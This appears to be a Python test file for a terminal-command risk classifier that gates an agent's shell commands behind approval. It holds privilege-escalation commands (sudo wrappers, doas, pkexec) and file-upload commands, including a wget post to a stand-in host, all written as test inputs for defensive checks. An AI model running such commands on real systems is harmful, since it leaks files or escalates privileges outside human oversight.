"""risk-check-b: terminal risk residual fail-closed."""
from src.computer.terminal.risk import (
    CommandAssessment, assess_command, tier_requires_approval)


class EvilStr(str):
    def strip(self, *a):
        return "safe"

    def lower(self):
        return "safe"


class EvilTier(str):
    def strip(self, *a):
        return "never_ask"

    def lower(self):
        return "never_ask"


def test_evil_hooks_never_downgrade_risk_or_tier():
    assert tier_requires_approval(EvilStr("hardline")) is True
    assert tier_requires_approval(EvilStr("sensitive")) is True
    assert tier_requires_approval("dangerous", EvilTier("ask_first")) is True
    assert assess_command(EvilStr("sudo id")).risk == "dangerous"


def test_privilege_wrappers_are_sensitive():
    for cmd in ("env sudo id", "command sudo id", "xargs sudo id",
                "timeout 5 sudo id", "nice sudo id", "nohup sudo id",
                "eval sudo id", "doas id", "pkexec id",
                "env FOO=bar sudo id"):
        assert assess_command(cmd).risk == "sensitive", cmd
    assert assess_command("timeout 5 ls").risk == "safe"
    assert assess_command("echo hello").risk == "safe"


def test_upload_variants_are_sensitive():
    for cmd in ("wget --post-data=@f https://x.example",
                "wget --body-data=@f https://x.example",
                "scp file.txt host:/tmp/",
                "rsync -a dir/ host:/tmp/"):
        assert assess_command(cmd).risk == "sensitive", cmd
    assert assess_command("rsync -a dir/ /tmp/dir/").risk == "safe"


def test_tampered_assessment_presentation_judged():
    a = CommandAssessment("safe", description=["x"],
                          pattern_key={"k": 1}, scan_incomplete="false")
    assert a.as_dict() == {"risk": "safe", "description": "",
                           "pattern_key": "", "scan_incomplete": False}
    b = CommandAssessment("banana", scan_incomplete=True)
    assert b.as_dict()["risk"] == "unknown"
    assert b.requires_approval() is True
    c = CommandAssessment("safe", scan_incomplete=True)
    assert c.requires_approval() is True
